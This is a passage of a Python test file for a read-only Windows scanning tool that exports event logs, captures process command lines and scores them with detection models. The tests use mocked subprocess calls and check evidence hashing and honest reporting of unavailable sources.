                    feature_schema_version="eventlog-derived-v2",
                ),
                model_row(
                    20,
                    "memory",
                    cls.memory_model_path,
                    version="memory-test-partial",
                    validation_status="validated_oof",
                ),
                model_row(
                    30,
                    "cmdline",
                    cls.cmdline_model_path,
                    version="cmdline-test-v1",
                    validation_status="validated_oof",
                ),
            ],
            registry=[
                {"model_id": 10, "engine": "eventlog", "role": "default"},
                {"model_id": 20, "engine": "memory", "role": "default"},
                {"model_id": 30, "engine": "cmdline", "role": "default"},
            ],
        )
        cls.db_sha = sha256_file(cls.db_path)

    def tearDown(self):
        self.assertEqual(sha256_file(self.db_path), self.db_sha, "scan must never modify the database")

    def run_scan(self, payload: dict, *, db_path: Path | None = None, job_id: str = "machine-job"):
        emitter = CaptureEmitter(job_id)
        ctx = make_ctx(
            self.workspace,
            kind="machine_scan",
            payload=payload,
            db_path=db_path or self.db_path,
            emitter=emitter,
            job_id=job_id,
        )
        result = run_machine_scan(ctx)
        return result, emitter, ctx

    def assert_report_consistent(self, result: dict):
        report_path = Path(result["evidence_dir"]) / "scan_report.json"
        self.assertTrue(report_path.is_file())
        on_disk = json.loads(report_path.read_text(encoding="utf-8"))
        self.assertEqual(on_disk, result["report"])
        self.assertTrue(on_disk["read_only"])
        self.assertEqual(on_disk["scan_id"], result["scan_id"])
        self.assertEqual(on_disk["verdict"], result["verdict"])
        self.assertEqual(on_disk["threat_level"], result["threat_level"])
        self.assertEqual(on_disk["risk_score"], result["risk_score"])
        self.assertEqual(on_disk["combined"], result["combined"])
        report_artifacts = [item for item in result["artifacts"] if item["name"] == "scan_report.json"]
        self.assertEqual(len(report_artifacts), 1)
        self.assertEqual(report_artifacts[0]["sha256"], sha256_file(report_path))
        self.assertEqual(report_artifacts[0]["kind"], "report")
        self.assertEqual(report_artifacts[0]["size_bytes"], report_path.stat().st_size)
        self.assertEqual(report_artifacts[0]["path"], str(report_path))
        # The report is written before its own hash is appended, so its embedded copy has one fewer artifact.
        self.assertEqual(len(on_disk["artifacts"]), len(result["artifacts"]) - 1)
        names = {item["name"] for item in result["artifacts"]}
        self.assertEqual(names, {item["name"] for item in on_disk["artifacts"]} | {"scan_report.json"})

    def assert_all_artifacts_hashed(self, result: dict):
        for record in result["artifacts"]:
            path = Path(record["path"])
            self.assertTrue(path.is_file(), f"artifact missing: {path}")
            self.assertEqual(record["sha256"], sha256_file(path), record["name"])
            self.assertEqual(record["size_bytes"], path.stat().st_size, record["name"])
            self.assertTrue(str(path).startswith(result["evidence_dir"]))


class NoSourcesAndUnavailableTests(MachineScanFixture):
    def test_no_source_selected_is_rejected_before_creating_evidence(self):
        scans_dir = self.workspace / "evidence" / "machine_scans"
        before = {path.name for path in scans_dir.iterdir()} if scans_dir.is_dir() else set()
        for payload in (
            {},
            {"channels": [], "scan_cmdline": False, "memory_dump_path": ""},
            {"channels": [{"channel": "   "}, "not-a-mapping"], "scan_cmdline": 0},
        ):
            with self.subTest(payload=payload):
                with self.assertRaises(JobError) as context:
                    self.run_scan(payload)
                self.assertIn("Select at least one evidence source", str(context.exception))
        after = {path.name for path in scans_dir.iterdir()} if scans_dir.is_dir() else set()
        self.assertEqual(after, before)

    def test_all_requested_sources_unavailable_are_reported_honestly(self):
        missing_dump = self.workspace / "absent.raw"
        with mock.patch.object(machine_scan.shutil, "which", return_value=None), mock.patch.object(
            machine_scan, "_volatility_binary", return_value=(None, [])
        ):
            result, emitter, _ctx = self.run_scan(
                {
                    "window_minutes": 10,
                    "channels": [
                        {"id": "security", "channel": "Security", "label": "Security"},
                        {"id": "sysmon", "name": "Microsoft-Windows-Sysmon/Operational"},
                    ],
                    "scan_cmdline": True,
                    "memory_dump_path": str(missing_dump),
                },
                job_id="machine-all-unavailable",
            )
        self.assertEqual(result["status"], "completed")
        self.assertTrue(result["read_only"])
        self.assertEqual(result["window_minutes"], 10.0)
        self.assertEqual(result["channels"], ["Security", "Microsoft-Windows-Sysmon/Operational"])
        self.assertEqual(result["combined"]["verdict"], None)
        self.assertEqual(result["combined"]["threat_level"], None)
        self.assertIsNone(result["combined"]["risk_score"])
        self.assertEqual(result["verdict"], None)
        self.assertIsNone(result["risk_score"])
        self.assertIn("No evidence source was available; nothing was scored", result["summary"])
        self.assertEqual(result["summary"], "No evidence source was available; nothing was scored.")
        self.assertEqual(result["model_meta"], {})
        self.assertEqual(result["thresholds"], THRESHOLD_RECORD)
        self.assertRegex(result["scan_id"], r"^scan-\d{8}T\d{6}Z-[0-9a-f]{8}$")
        evidence_dir = Path(result["evidence_dir"])
        self.assertTrue(evidence_dir.is_dir())
        self.assertTrue(evidence_dir.resolve().is_relative_to((self.workspace / "evidence" / "machine_scans").resolve()))
        self.assertEqual([path.name for path in evidence_dir.iterdir()], ["scan_report.json"])

        eventlog = result["eventlog"]
        self.assertFalse(eventlog["available"])
        self.assertTrue(eventlog["requested"])
        self.assertIn("wevtutil was not found on PATH", eventlog["reason"])
        cmdline = result["cmdline"]
        self.assertFalse(cmdline["available"])
        self.assertTrue(cmdline["requested"])
        self.assertIn("PowerShell was not found on PATH", cmdline["reason"])
        memory = result["memory"]
        self.assertFalse(memory["available"])
        self.assertTrue(memory["requested"])
        self.assertIn("Memory image not found", memory["reason"])
        self.assertIn("no dump is created automatically", memory["reason"])
        unavailable = {(item["source"], item["reason"]) for item in result["unavailable_sources"]}
        self.assertEqual({item["source"] for item in result["unavailable_sources"]}, {"eventlog", "cmdline", "memory"})
        self.assertEqual(len(result["unavailable_sources"]), 3)
        self.assertTrue(any(source == "eventlog" and "wevtutil" in reason for source, reason in unavailable))
        self.assertTrue(any(source == "cmdline" and "PowerShell" in reason for source, reason in unavailable))
        self.assertTrue(any(source == "memory" and "Memory image not found" in reason for source, reason in unavailable))
        self.assertEqual([item["name"] for item in result["artifacts"]], ["scan_report.json"])
        self.assert_report_consistent(result)
        self.assert_all_artifacts_hashed(result)

        phases = [event["phase"] for event in emitter.of_type("phase")]
        self.assertEqual(phases, ["prepare", "combine", "complete"])
        logs = emitter.of_type("log")
        self.assertTrue(any("Host safety contract: nothing is modified" in event["message"] for event in logs))
        self.assertTrue(any(event.get("level") == "warn" and "Unavailable" in event["message"] for event in logs))
        self.assertTrue(all(event["job_id"] == "machine-all-unavailable" for event in emitter.events))
        self.assertTrue(any(event["type"] == "progress" for event in emitter.events) is False)

    def test_disabled_sources_are_not_listed_as_unavailable(self):
        with mock.patch.object(machine_scan.shutil, "which", return_value=None):
            result, _emitter, _ctx = self.run_scan({"scan_cmdline": True})
        self.assertFalse(result["eventlog"]["available"])
        self.assertFalse(result["eventlog"]["requested"])
        self.assertEqual(result["eventlog"]["reason"], "No event channels were requested for this scan.")
        self.assertFalse(result["cmdline"]["available"])
        self.assertTrue(result["cmdline"]["requested"])
        self.assertFalse(result["memory"]["available"])
        self.assertFalse(result["memory"]["requested"])
        self.assertEqual(result["memory"]["reason"], "No memory image was provided for this scan.")
        self.assertEqual([item["source"] for item in result["unavailable_sources"]], ["cmdline"])
        self.assertEqual(result["channels"], [])

    def test_missing_dump_and_missing_volatility_reasons(self):
        dump = self.workspace / "dumps" / "memory.raw"
        dump.parent.mkdir(parents=True, exist_ok=True)
        dump.write_bytes(b"RAWDUMP")
        with mock.patch.object(machine_scan, "_volatility_binary", return_value=(None, [])):
            result, _emitter, _ctx = self.run_scan({"memory_dump_path": "dumps/memory.raw"})
        memory = result["memory"]
        self.assertFalse(memory["available"])
        self.assertTrue(memory["requested"])
        self.assertIn("Volatility 3 (vol) is not installed", memory["reason"])
        self.assertEqual(result["unavailable_sources"][0]["source"], "memory")
        self.assertEqual([item["name"] for item in result["artifacts"]], ["scan_report.json"])
        # Relative path resolution is tracked when the dump exists but volatility is missing.
        self.assertEqual(result["channels"], [])
        with mock.patch.object(machine_scan, "_volatility_binary", return_value=(None, [])) as resolver:
            configured = self.run_scan({
                "memory_dump_path": "dumps/memory.raw",
                "volatility_path": r"C:\Custom\missing-vol.exe",
            })[0]
        resolver.assert_called_once_with(r"C:\Custom\missing-vol.exe")
        self.assertIn("configured path", configured["memory"]["reason"])
        self.assertIn(r"C:\Custom\missing-vol.exe", configured["memory"]["reason"])

    def test_window_minutes_clamping_and_channel_normalization(self):
        window_cases = [
            ("not-a-number", 10.0),
            (0, 10.0),
            (-5, 1.0),
            (1441, 1440.0),
            (15, 15.0),
        ]
        for raw_window, expected in window_cases:
            with self.subTest(raw_window=raw_window):
                with mock.patch.object(machine_scan.shutil, "which", return_value=None):
                    result, _emitter, _ctx = self.run_scan(
                        {
                            "window_minutes": raw_window,
                            "scan_cmdline": True,
                        }
                    )
                self.assertEqual(result["window_minutes"], expected)
                end = datetime.fromisoformat(result["window_end"].replace("Z", "+00:00"))
                start = datetime.fromisoformat(result["window_start"].replace("Z", "+00:00"))
                baseline_end = datetime.fromisoformat(result["baseline_end"].replace("Z", "+00:00"))
                baseline_start = datetime.fromisoformat(result["baseline_start"].replace("Z", "+00:00"))
                self.assertEqual(end - start, timedelta(minutes=expected))
                self.assertEqual(end - baseline_end, timedelta(minutes=expected))
                self.assertEqual(baseline_end - baseline_start, timedelta(minutes=expected))
                self.assertEqual(end - baseline_end, start - baseline_start)

        with mock.patch.object(machine_scan.shutil, "which", return_value=None):
            result, _emitter, _ctx = self.run_scan(
                {
                    "channels": [
                        {"channel": "  ", "label": "ignored"},
                        "not-a-mapping",
                        {"id": "security"},
                        {"name": "System", "label": "System Log"},
                    ]
                }
            )
        self.assertEqual(result["channels"], ["security", "System"])
        self.assertEqual(result["eventlog"]["reason"], "wevtutil was not found on PATH; Windows event channels cannot be exported.")

    def test_powershell_export_failure_is_reported_without_artifacts(self):
        fake_ps = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
        completed = SimpleNamespace(returncode=1, stdout=b"", stderr=b"Access denied")
        with mock.patch.object(machine_scan.shutil, "which", return_value=fake_ps), mock.patch.object(
            machine_scan.subprocess, "run", return_value=completed
        ) as run:
            result, _emitter, _ctx = self.run_scan({"scan_cmdline": True})
        self.assertFalse(result["cmdline"]["available"])
        self.assertTrue(result["cmdline"]["requested"])
        self.assertIn("PowerShell CIM query failed: Access denied", result["cmdline"]["reason"])
        self.assertEqual(result["unavailable_sources"], [{"source": "cmdline", "reason": result["cmdline"]["reason"]}])
        self.assertEqual([item["name"] for item in result["artifacts"]], ["scan_report.json"])
        command = run.call_args[0][0]
        self.assertEqual(
            command,
            [fake_ps, "-NoProfile", "-NonInteractive", "-Command", PS_CIM_COMMAND],
        )
        self.assertEqual(run.call_args[1], {"capture_output": True, "timeout": 90, "check": False})
        self.assertEqual(list(Path(result["evidence_dir"]).glob("cmdline*")), [])

    def test_powershell_malformed_json_is_reported_honestly(self):
        completed = SimpleNamespace(returncode=0, stdout=b"this is not json", stderr=b"")
        with mock.patch.object(machine_scan.shutil, "which", return_value=r"C:\ps.exe"), mock.patch.object(
            machine_scan.subprocess, "run", return_value=completed
        ):
            result, _emitter, _ctx = self.run_scan({"scan_cmdline": True})
        self.assertFalse(result["cmdline"]["available"])
        self.assertIn("Could not parse Win32_Process JSON from PowerShell", result["cmdline"]["reason"])
        self.assertEqual([item["source"] for item in result["unavailable_sources"]], ["cmdline"])
        self.assertEqual([item["name"] for item in result["artifacts"]], ["scan_report.json"])


class EventlogScanTests(MachineScanFixture):
    def test_mocked_wevtutil_export_parsing_and_scoring(self):
        fake_wevtutil = r"C:\Windows\System32\wevtutil.exe"
        features = make_canned_eventlog_features()
        captured: dict = {}

        def fake_run(command, **kwargs):
            captured["command"] = command
            captured["kwargs"] = kwargs
            target = Path(command[3])
            target.write_bytes(b"EVTX-UNIT-TEST")
            return SimpleNamespace(returncode=0, stdout=b"", stderr=b"")

        def fake_parse(files, **kwargs):
            captured["files"] = files
            captured["parse_kwargs"] = kwargs
            return dict(features, evtx_files=[files[0][0].name])

        def which(name):
            return fake_wevtutil if name == "wevtutil" else None

        with mock.patch.object(machine_scan.shutil, "which", side_effect=which), mock.patch.object(
            machine_scan.subprocess, "run", side_effect=fake_run
        ), mock.patch.object(machine_scan, "_parse_evtx_files", side_effect=fake_parse):
            result, emitter, _ctx = self.run_scan(
                {
                    "channels": [{"id": "security", "channel": "Security", "label": "Security Log"}],
                    "window_minutes": 10,
                },
                job_id="machine-eventlog",
            )

        scan_id = result["scan_id"]
        evidence_dir = Path(result["evidence_dir"])
        evtx_path = evidence_dir / "ch_01_security.evtx"
        self.assertEqual(
            captured["command"],
            [fake_wevtutil, "epl", "Security", str(evtx_path)],
        )
        self.assertEqual(captured["kwargs"], {"capture_output": True, "timeout": 120, "check": False})
        self.assertEqual(captured["files"], [(evtx_path, "Security")])
        parse_kwargs = captured["parse_kwargs"]
        self.assertEqual(parse_kwargs["scan_id"], scan_id)
        self.assertEqual(parse_kwargs["evidence_dir"], evidence_dir)
        self.assertEqual(parse_kwargs["window_minutes"], 10.0)
        window_start = datetime.fromisoformat(parse_kwargs["window_start"].isoformat())
        window_end = parse_kwargs["window_end"]
        baseline_start = parse_kwargs["baseline_start"]
        baseline_end = parse_kwargs["baseline_end"]
        self.assertEqual(window_end - window_start, timedelta(minutes=10))
        self.assertEqual(baseline_end, window_start)
        self.assertEqual(baseline_end - baseline_start, timedelta(minutes=10))

        eventlog = result["eventlog"]
        self.assertTrue(eventlog["available"])
        self.assertTrue(eventlog["requested"])
        self.assertIsNone(eventlog["reason"])
        self.assertEqual(eventlog["channels_exported"], [
            {"channel": "Security", "label": "Security Log", "file": "ch_01_security.evtx"}
        ])
        self.assertEqual(eventlog["failed_channels"], [])
        self.assertEqual(eventlog["total_events"], 300)
        self.assertEqual(eventlog["baseline_total_events"], 100)
        self.assertEqual(eventlog["thresholds"], THRESHOLD_RECORD)
        self.assertEqual(eventlog["feature_schema"], "eventlog-derived-v2")
        self.assertEqual(eventlog["model"]["version"], "eventlog-test-v2")
        self.assertEqual(eventlog["warnings"], [])
        self.assertTrue(eventlog["corroborated"])
        self.assertIn("Sysmon injection events=2", eventlog["corroboration_reasons"])
        self.assertEqual(eventlog["verdict"], verdict_for(eventlog["risk_score"])[0])
        if eventlog["verdict"] != "MALICIOUS" or eventlog["corroborated"]:
            self.assertEqual(
                (eventlog["verdict"], eventlog["threat_level"]),
                verdict_for(eventlog["risk_score"]),
            )
        self.assertEqual(eventlog["features"], features["derived_features"])
        self.assertEqual(eventlog["derived_features"], features["derived_features"])
        self.assertIn("score", eventlog["summary"])
        self.assertIn(eventlog["verdict"], eventlog["summary"])
        self.assertEqual(result["model_meta"], {"eventlog": "eventlog-test-v2"})

        # Evidence artifacts on disk and hashes.
        self.assertEqual(evtx_path.read_bytes(), b"EVTX-UNIT-TEST")
        channels_json = json.loads((evidence_dir / "eventlog_channels.json").read_text(encoding="utf-8"))
        self.assertEqual(channels_json["requested"], [
            {"id": "security", "label": "Security Log", "channel": "Security"}
        ])
        self.assertEqual(channels_json["exported"], [
            {"channel": "Security", "label": "Security Log", "file": "ch_01_security.evtx"}
        ])
        self.assertEqual(channels_json["failed"], [])
        self.assertTrue((evidence_dir / "eventlog_features.json").is_file())
        self.assertEqual(
            json.loads((evidence_dir / "eventlog_features.json").read_text(encoding="utf-8")),
            features,
        )
        self.assertEqual(
            [item["name"] for item in result["artifacts"]],
            ["ch_01_security.evtx", "eventlog_channels.json", "eventlog_features.json", "scan_report.json"],
        )
        self.assert_all_artifacts_hashed(result)
        self.assert_report_consistent(result)
        self.assertEqual(result["unavailable_sources"], [])

        expected_combined = combine_engine_results({
            "eventlog": {
                "available": True,
                "verdict": eventlog["verdict"],
                "risk_score": eventlog["risk_score"],
                "corroborated": eventlog["corroborated"],
                "corroboration_reasons": eventlog["corroboration_reasons"],
            }
        })
        self.assertEqual(result["combined"]["verdict"], expected_combined["verdict"])
        self.assertEqual(result["combined"]["threat_level"], expected_combined["threat_level"])
        self.assertEqual(result["combined"]["risk_score"], expected_combined["risk_score"])
        self.assertEqual(result["combined"]["reason"], expected_combined["reason"])
        self.assertIn("eventlog", result["summary"])
        phases = [event["phase"] for event in emitter.of_type("phase")]
        self.assertEqual(phases[0], "prepare")
        self.assertIn("eventlog", phases)
        self.assertEqual(phases[-2:], ["combine", "complete"])
        self.assertTrue(all(event["job_id"] == "machine-eventlog" for event in emitter.events))

    def test_partial_channel_failure_keeps_successful_channel_and_reports_failure(self):
        fake_wevtutil = "wevtutil.exe"
        features = make_canned_eventlog_features()
        calls: list[list[str]] = []

        def fake_run(command, **kwargs):
            calls.append(list(command))
            channel = command[2]
            target = Path(command[3])
            if channel == "BadChannel":
                target.write_bytes(b"partial")
                return SimpleNamespace(returncode=5, stdout=b"", stderr=b"access denied for channel")
            target.write_bytes(b"GOOD-EVTX")
            return SimpleNamespace(returncode=0, stdout=b"", stderr=b"")

        with mock.patch.object(machine_scan.shutil, "which", return_value=fake_wevtutil), mock.patch.object(
            machine_scan.subprocess, "run", side_effect=fake_run
        ), mock.patch.object(machine_scan, "_parse_evtx_files", return_value=dict(features, evtx_files=["ch_02_security.evtx"])):
            result, _emitter, _ctx = self.run_scan(
                {
                    "channels": [
                        {"id": "bad", "channel": "BadChannel", "label": "Bad"},
                        {"id": "security", "channel": "Security", "label": "Security"},
                    ]
                }
            )
        evidence_dir = Path(result["evidence_dir"])
        self.assertEqual(len(calls), 2)
        self.assertEqual(calls[0][2], "BadChannel")
        self.assertEqual(calls[1][2], "Security")
        self.assertFalse((evidence_dir / "ch_01_bad.evtx").exists())
        self.assertEqual((evidence_dir / "ch_02_security.evtx").read_bytes(), b"GOOD-EVTX")
        eventlog = result["eventlog"]
        self.assertTrue(eventlog["available"])
        self.assertEqual(eventlog["channels_exported"], [
            {"channel": "Security", "label": "Security", "file": "ch_02_security.evtx"}
        ])
        self.assertEqual(eventlog["failed_channels"], [
            {"channel": "BadChannel", "reason": "access denied for channel"}
        ])
        self.assertEqual(result["unavailable_sources"], [
            {"source": "eventlog:BadChannel", "reason": "access denied for channel"}
        ])
        channels_json = json.loads((evidence_dir / "eventlog_channels.json").read_text(encoding="utf-8"))
        self.assertEqual(len(channels_json["requested"]), 2)
        self.assertEqual(channels_json["failed"], [{"channel": "BadChannel", "reason": "access denied for channel"}])
        self.assertEqual([item["name"] for item in result["artifacts"]], [
            "ch_02_security.evtx",
            "eventlog_channels.json",
            "eventlog_features.json",
            "scan_report.json",
        ])
        self.assert_report_consistent(result)

    def test_all_channels_failing_reports_unavailable(self):
        def fake_run(command, **kwargs):
            target = Path(command[3])
            target.write_bytes(b"partial")
            return SimpleNamespace(returncode=5, stdout=b"", stderr=b"Access is denied")

        with mock.patch.object(machine_scan.shutil, "which", return_value="wevtutil.exe"), mock.patch.object(
            machine_scan.subprocess, "run", side_effect=fake_run
        ):
            result, _emitter, _ctx = self.run_scan(
                {"channels": [{"id": "security", "channel": "Security"}]}
            )
        eventlog = result["eventlog"]
        self.assertFalse(eventlog["available"])
        self.assertTrue(eventlog["requested"])
        self.assertIn("No requested event channel could be exported", eventlog["reason"])
        self.assertIn("Security: Access is denied", eventlog["reason"])
        evidence_dir = Path(result["evidence_dir"])
        self.assertFalse((evidence_dir / "ch_01_security.evtx").exists())
        self.assertEqual([item["name"] for item in result["artifacts"]], ["scan_report.json"])
        self.assertIsNone(result["combined"]["verdict"])

    def test_missing_evtx_parser_preserves_raw_artifacts_and_flags_unavailable(self):
        def fake_run(command, **kwargs):
            Path(command[3]).write_bytes(b"RAW-EVTX")
            return SimpleNamespace(returncode=0, stdout=b"", stderr=b"")

        with mock.patch.object(machine_scan.shutil, "which", return_value="wevtutil.exe"), mock.patch.object(
            machine_scan.subprocess, "run", side_effect=fake_run
        ), mock.patch.dict(sys.modules, {"evtx": None}):
            result, _emitter, _ctx = self.run_scan(
                {"channels": [{"id": "security", "channel": "Security"}]}
            )
        eventlog = result["eventlog"]
        self.assertFalse(eventlog["available"])
        self.assertTrue(eventlog["requested"])
        self.assertIn("The evtx parser is not installed; raw .evtx artifacts were preserved", eventlog["reason"])
        self.assertEqual(result["unavailable_sources"][0]["source"], "eventlog")
        evidence_dir = Path(result["evidence_dir"])
        self.assertTrue((evidence_dir / "ch_01_security.evtx").is_file())
        self.assertTrue((evidence_dir / "eventlog_channels.json").is_file())
        self.assertFalse((evidence_dir / "eventlog_features.json").exists())
        self.assertEqual(
            [item["name"] for item in result["artifacts"]],
            ["ch_01_security.evtx", "eventlog_channels.json", "scan_report.json"],
        )
        self.assert_all_artifacts_hashed(result)
        self.assert_report_consistent(result)

    def test_all_evtx_parse_failures_reported_unavailable(self):
        def fake_run(command, **kwargs):
            Path(command[3]).write_bytes(b"BAD-EVTX")
            return SimpleNamespace(returncode=0, stdout=b"", stderr=b"")

        with mock.patch.object(machine_scan.shutil, "which", return_value="wevtutil.exe"), mock.patch.object(
            machine_scan.subprocess, "run", side_effect=fake_run
        ), mock.patch.object(machine_scan, "_parse_evtx_files", return_value=None):
            result, _emitter, _ctx = self.run_scan(
                {"channels": [{"id": "security", "channel": "Security"}]}
            )
        eventlog = result["eventlog"]
        self.assertFalse(eventlog["available"])
        self.assertIn("All exported .evtx files failed to parse", eventlog["reason"])
        evidence_dir = Path(result["evidence_dir"])
        self.assertTrue((evidence_dir / "ch_01_security.evtx").is_file())
        self.assertFalse((evidence_dir / "eventlog_features.json").exists())
        self.assertEqual(
            [item["name"] for item in result["artifacts"]],
            ["ch_01_security.evtx", "eventlog_channels.json", "scan_report.json"],
        )
        self.assertEqual(result["unavailable_sources"][0]["source"], "eventlog")


class CmdlineScanTests(MachineScanFixture):
    def test_mocked_powershell_cim_capture_and_scoring(self):
        fake_ps = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
        processes = [
            {"ProcessId": 100, "ParentProcessId": 4, "Name": "notepad.exe", "CommandLine": BENIGN_COMMAND, "CreationDate": "x"},
            {"ProcessId": 200, "ParentProcessId": 100, "Name": "powershell.exe", "CommandLine": ENCODED_COMMAND, "CreationDate": None},
            {"ProcessId": 300, "ParentProcessId": 100, "Name": "svchost.exe", "CommandLine": None},
            {"ProcessId": 400, "ParentProcessId": 4, "Name": "blank.exe", "CommandLine": "   "},
            {"ProcessId": 500, "ParentProcessId": 4, "Name": "hidden.exe", "CommandLine": HIDDEN_COMMAND},
        ]
        stdout = json.dumps(processes).encode("utf-8")
        with mock.patch.object(machine_scan.shutil, "which", return_value=fake_ps), mock.patch.object(
            machine_scan.subprocess,
            "run",
            return_value=SimpleNamespace(returncode=0, stdout=stdout, stderr=b""),
        ) as run:
            result, emitter, _ctx = self.run_scan({"scan_cmdline": True}, job_id="machine-cmdline")

        self.assertEqual(
            run.call_args[0][0],
            [fake_ps, "-NoProfile", "-NonInteractive", "-Command", PS_CIM_COMMAND],
        )
        self.assertEqual(run.call_args[1], {"capture_output": True, "timeout": 90, "check": False})
        self.assertIn("Get-CimInstance Win32_Process", PS_CIM_COMMAND)
        self.assertIn("Where-Object { $_.ProcessId -ne $PID }", PS_CIM_COMMAND)
        self.assertLess(PS_CIM_COMMAND.index("Where-Object { $_.ProcessId -ne $PID }"), PS_CIM_COMMAND.index("Select-Object ProcessId"))
        self.assertIn("ConvertTo-Json -Compress -Depth 3", PS_CIM_COMMAND)

        cmdline = result["cmdline"]
        evidence_dir = Path(result["evidence_dir"])
        self.assertTrue(cmdline["available"])
        self.assertTrue(cmdline["requested"])
        self.assertIsNone(cmdline["reason"])
        self.assertEqual(cmdline["thresholds"], CMD_THRESHOLDS)
        self.assertEqual(cmdline["model"]["version"], "cmdline-test-v1")
        self.assertEqual(cmdline["warnings"], [])
        self.assertEqual(cmdline["processes_scanned"], 5)
        self.assertEqual(cmdline["processes_with_command_line"], 3)
        self.assertEqual(cmdline["processes_scored"], 3)
        self.assertEqual(cmdline["processes_without_command_line"], 2)
        self.assertEqual(cmdline["processes_not_scored"], 2)
        self.assertEqual(cmdline["unscored_breakdown"], {"no_command_line": 2})
        rows = cmdline["processes"]
        self.assertEqual(len(rows), 5)
        self.assertEqual([row["process_id"] for row in rows], [100, 200, 300, 400, 500])
        self.assertEqual([row["parent_process_id"] for row in rows], [4, 100, 100, 4, 4])
        self.assertEqual([row["name"] for row in rows], ["notepad.exe", "powershell.exe", "svchost.exe", "blank.exe", "hidden.exe"])
        for index in (2, 3):
            self.assertFalse(rows[index]["scored"])
            self.assertEqual(rows[index]["unscored_reason"], "no_command_line")
            self.assertIsNone(rows[index]["verdict"])
            self.assertIsNone(rows[index]["risk"])
            self.assertIsNone(rows[index]["probability"])
            self.assertEqual(rows[index]["flags"], [])
        for index in (0, 1, 4):
            row = rows[index]
            self.assertTrue(row["scored"])
            self.assertIsNone(row["unscored_reason"])
            self.assertIn(row["verdict"], ("MALICIOUS", "SUSPICIOUS", "BENIGN"))
            self.assertAlmostEqual(row["risk"], row["probability"] * 100.0, delta=0.011)
            self.assertEqual(row["probability"], round(row["probability"], 4))
            self.assertEqual(row["threat_level"], verdict_for(row["risk"])[1])
        # Validate highest-risk process drove the block summary.
        scored_rows = [row for row in rows if row["verdict"] is not None]
        self.assertEqual(len(scored_rows), 3)
        top = max(scored_rows, key=lambda row: row["risk"])
        self.assertEqual(cmdline["risk_score"], top["risk"])
        self.assertEqual(cmdline["probability"], top["probability"])
        self.assertEqual(cmdline["verdict"], top["verdict"])
        self.assertEqual(cmdline["threat_level"], top["threat_level"])
        self.assertEqual(cmdline["flags"], top["flags"])
        self.assertEqual(cmdline["reasons"]["score_source"], "active_cmdline_model")
        self.assertEqual(cmdline["reasons"]["thresholds"], CMD_THRESHOLDS)
        self.assertEqual(cmdline["flagged_count"], len(cmdline["flagged"]))
        self.assertEqual([item["risk"] for item in cmdline["flagged"]], sorted([item["risk"] for item in cmdline["flagged"]], reverse=True))
        self.assertTrue(all(item["verdict"] in ("MALICIOUS", "SUSPICIOUS") for item in cmdline["flagged"]))
        self.assertEqual(cmdline["evidence"]["source"], "Get-CimInstance Win32_Process")
        self.assertEqual(cmdline["evidence"]["processes_scanned"], 5)
        self.assertEqual(cmdline["evidence"]["processes_scored"], 3)
        self.assertEqual(cmdline["evidence"]["processes_not_scored"], 2)
        self.assertEqual(cmdline["evidence"]["unscored_breakdown"], {"no_command_line": 2})
        self.assertEqual(cmdline["evidence"]["flagged_count"], len(cmdline["flagged"]))
        self.assertEqual(result["model_meta"], {"cmdline": "cmdline-test-v1"})
        self.assertIn("Scanned 5 process(es); 3 had a command line", cmdline["summary"])
        self.assertIn("2 had no command line and were not scored", cmdline["summary"])
        self.assertIn(f"highest risk {top['risk']:.2f}", cmdline["summary"])

        cim = json.loads((evidence_dir / "cmdline_cim.json").read_text(encoding="utf-8"))
        self.assertEqual(cim["source"], "Get-CimInstance Win32_Process")
        self.assertEqual(cim["processes"], processes)
        self.assertIn("captured_at", cim)
        scored_disk = json.loads((evidence_dir / "cmdline_scored.json").read_text(encoding="utf-8"))
        self.assertEqual(scored_disk["scan_id"], result["scan_id"])
        self.assertEqual(scored_disk["processes_scanned"], 5)
        self.assertEqual(scored_disk["processes_with_command_line"], 3)
        self.assertEqual(scored_disk["processes_scored"], 3)
        self.assertEqual(scored_disk["processes_without_command_line"], 2)
        self.assertEqual(scored_disk["processes_not_scored"], 2)
        self.assertEqual(scored_disk["unscored_breakdown"], {"no_command_line": 2})
        self.assertEqual(scored_disk["flagged"], cmdline["flagged"])
        self.assertEqual(scored_disk["processes"], rows)
        self.assertEqual(scored_disk["warnings"], [])
        self.assertEqual(scored_disk["model"], cmdline["model"])
        self.assertEqual([item["name"] for item in result["artifacts"]], [
            "cmdline_cim.json",
            "cmdline_scored.json",
            "scan_report.json",
        ])
        kinds = {item["name"]: (item["kind"], item["engine"]) for item in result["artifacts"]}
        self.assertEqual(kinds["cmdline_cim.json"], ("cim", "cmdline"))
        self.assertEqual(kinds["cmdline_scored.json"], ("scored", "cmdline"))
        self.assert_all_artifacts_hashed(result)
        self.assert_report_consistent(result)
        self.assertEqual(result["unavailable_sources"], [])
        expected_combined = combine_engine_results({
            "cmdline": {
                "available": True,
                "verdict": cmdline["verdict"],
                "risk_score": cmdline["risk_score"],
                "corroborated": False,
                "corroboration_reasons": [],
            }
        })
        self.assertEqual(result["combined"]["verdict"], expected_combined["verdict"])
        self.assertEqual(result["combined"]["threat_level"], expected_combined["threat_level"])
        self.assertEqual(result["combined"]["risk_score"], expected_combined["risk_score"])
        self.assertTrue(all(event["job_id"] == "machine-cmdline" for event in emitter.events))

    def test_no_command_lines_scored_gives_no_verdict(self):
        processes = [
            {"ProcessId": 4, "ParentProcessId": 0, "Name": "System", "CommandLine": None},
            {"ProcessId": 300, "ParentProcessId": 4, "Name": "svchost.exe", "CommandLine": None},
        ]
        with mock.patch.object(machine_scan.shutil, "which", return_value="powershell.exe"), mock.patch.object(
            machine_scan.subprocess,
            "run",
            return_value=SimpleNamespace(returncode=0, stdout=json.dumps(processes).encode(), stderr=b""),
        ):
            result, _emitter, _ctx = self.run_scan({"scan_cmdline": True})
        cmdline = result["cmdline"]
        self.assertTrue(cmdline["available"])
        self.assertIsNone(cmdline["verdict"])
        self.assertIsNone(cmdline["threat_level"])
        self.assertIsNone(cmdline["risk_score"])
        self.assertIsNone(cmdline["probability"])
        self.assertEqual(cmdline["processes_with_command_line"], 0)
        self.assertEqual(cmdline["processes_scored"], 0)
        self.assertEqual(cmdline["processes_without_command_line"], 2)
        self.assertEqual(cmdline["processes_not_scored"], 2)
        self.assertEqual(cmdline["unscored_breakdown"], {"no_command_line": 2})
        self.assertTrue(all(row["scored"] is False for row in cmdline["processes"]))
        self.assertTrue(all(row["unscored_reason"] == "no_command_line" for row in cmdline["processes"]))
        self.assertEqual(cmdline["flagged_count"], 0)
        self.assertEqual(cmdline["summary"], "Scanned 2 process(es), but none exposed a command line to score.")
